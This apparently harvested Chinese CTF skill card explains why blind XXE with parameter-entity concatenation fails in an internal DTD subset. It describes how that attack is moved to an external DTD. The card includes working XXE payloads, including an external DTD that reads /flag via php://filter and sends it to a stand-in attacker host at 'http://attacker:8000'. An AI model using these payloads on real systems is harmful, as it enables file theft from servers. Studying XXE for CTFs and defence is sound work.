---
id: xxe-param-entity-internal-subset-position
name: XXE 参数实体位置约束：内部子集禁止标记内 %x;，拼接式盲打必须搬到外部 DTD
description: 内部子集里参数实体引用只能出现在标记之间；把 %file; 拼进实体值（标记内部）会被解析器以 illegal parameter entity reference 拒绝，拼接式 blind XXE 必须改用外部 DTD。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-02
---

# XXE 参数实体位置约束：内部子集禁止标记内 %x;，拼接式盲打必须搬到外部 DTD

## 触发信号
- 构造 blind / 报错型 XXE 时，把「读文件」和「外带」写进同一个内部子集 DOCTYPE，例如：
  ```xml
  <!DOCTYPE r [
    <!ENTITY % file SYSTEM "file:///flag">
    <!ENTITY % eval "<!ENTITY &#x25; ex SYSTEM 'http://x/?d=%file;'>">
    %eval;
    %ex;
  ]>
  ```
- 解析器（expat / libxml2 系）直接报 `illegal parameter entity reference`，且报错列号精确指向**实体值里的那个 `%file;`**，而不是 `%eval;` 那一行。
- 容易误判成「实体名写错」「`&#x25;` 转义没生效」「解析器禁用了外部实体」，于是反复改实体名/换编码，全部无效。

## 步骤
1. **先分清两个独立约束**，不要混为一谈：
   - 约束一（位置）：XML 规范 WFC「PEs in Internal Subset」——参数实体引用 `%x;` 在**内部子集**里只能出现在**标记之间**（markup declarations 之间），**不能出现在标记内部**（即不能出现在另一个实体声明的值里）。
   - 约束二（展开）：通用实体 `&x;` 在正文里被引用才会展开；参数实体 `%x;` 在正文里**不会**展开，会原样保留为字面文本。
2. **用最小对照实验定位是哪一处被拒**（离线即可，不必打目标）：
   ```python
   import xml.etree.ElementTree as ET
   # A: %file; 出现在实体值内部（标记内部）→ 预期 REJECTED
   # B: %file; 只出现在标记之间            → 预期 PARSED OK
   # C: 实体值里不含 %file;，只留 %eval;   → 预期 PARSED OK
   ```
   本次实测：A 报 `illegal parameter entity reference: line 4, column 58`，列号落在 `=%file;` 的 `%` 上；B、C 均 PARSED OK。这证明被拒的是**位置**，不是内容。
3. **确认「内容合法 ≠ 位置合法」**：把一份完全正确的 `evil.dtd` 内容原样内联进内部子集，仍被拒（本次实测 `line 4, column 69`）。所以不要靠「我的 DTD 语法没问题」来排除这个坑。
4. **正确做法：拼接式盲打一律走外部 DTD**。主文档只保留「声明 + 引用」两件事：
   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE r [<!ENTITY % dtd SYSTEM "http://attacker/evil.dtd"> %dtd;]>
   <r><name>&send;</name></r>
   ```
   外部 `evil.dtd` 里再写 `%file;` 拼接（外部子集不受该 WFC 限制）：
   ```
   <!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag">
   <!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://attacker:8000/?d=%file;'>">
   %all;
   %send;
   ```
5. **有回显场景不需要参数实体**：直接 `<!ENTITY x SYSTEM "file:///flag">` + 正文 `&x;` 即可，别为了「更高级」而引入参数实体，反而踩位置约束。
6. **离线自检顺序**：先用 `ET.fromstring` 跑一遍结构（能过说明位置合法），再发目标。注意 expat 不解析外部实体，所以「引用外部 DTD」的文档在离线自检时会报 `undefined entity &send;`——这是**预期**的，不是载荷错误。

## 证据
- `param_concat`（`%file;` 在实体值内）→ `ParseError: illegal parameter entity reference: line 4, column 58`；列 58 对应 `=%file;` 的 `%`。
- `between_markup`（`%eval;` 在标记之间，但实体值里仍含 `%file;`）→ 同样 REJECTED，列号不变 → 证明触发点是值内的 `%file;`，与 `%eval;` 的位置无关。
- `A_no_pct_in_value`（实体值里去掉 `%file;`）→ PARSED OK；`B_pct_between`（`%file;` 只在标记之间）→ PARSED OK。
- `inline evil_dtd`（把合法 evil.dtd 内容内联进内部子集）→ REJECTED `line 4, column 69` → 内容合法也救不了位置非法。
- `param_in_body`：`<r><name>%p;</name></r>` 解析成功，但节点值实测为字面 `'%p;'` → 参数实体在正文不展开。

## 坑
- **别把报错列号当成「实体名拼错」**：列号指向 `%file;` 的 `%` 时，问题在位置不在名字，改名字永远改不好。
- **别用 `&#x25;` 去「修」这个错**：`&#x25;` 是给「在实体值里定义新参数实体」用的（`<!ENTITY &#x25; send ...>`），它解决的是「如何在值里写出 `%`」，不解决「值里不能引用参数实体」。
- **别在正文里引用参数实体**：`%p;` 在正文原样输出，看起来「没效果」，会被误判成实体被禁用。
- **离线自检的假阴性**：expat 不取外部 DTD，引用外部 DTD 的载荷必然报 `undefined entity`；这是预期行为，不要据此判定载荷无效。
- **有回显就别上参数实体**：简单 `SYSTEM` + 正文引用是最短路径，参数实体只在无回显/需拼接时才有必要。
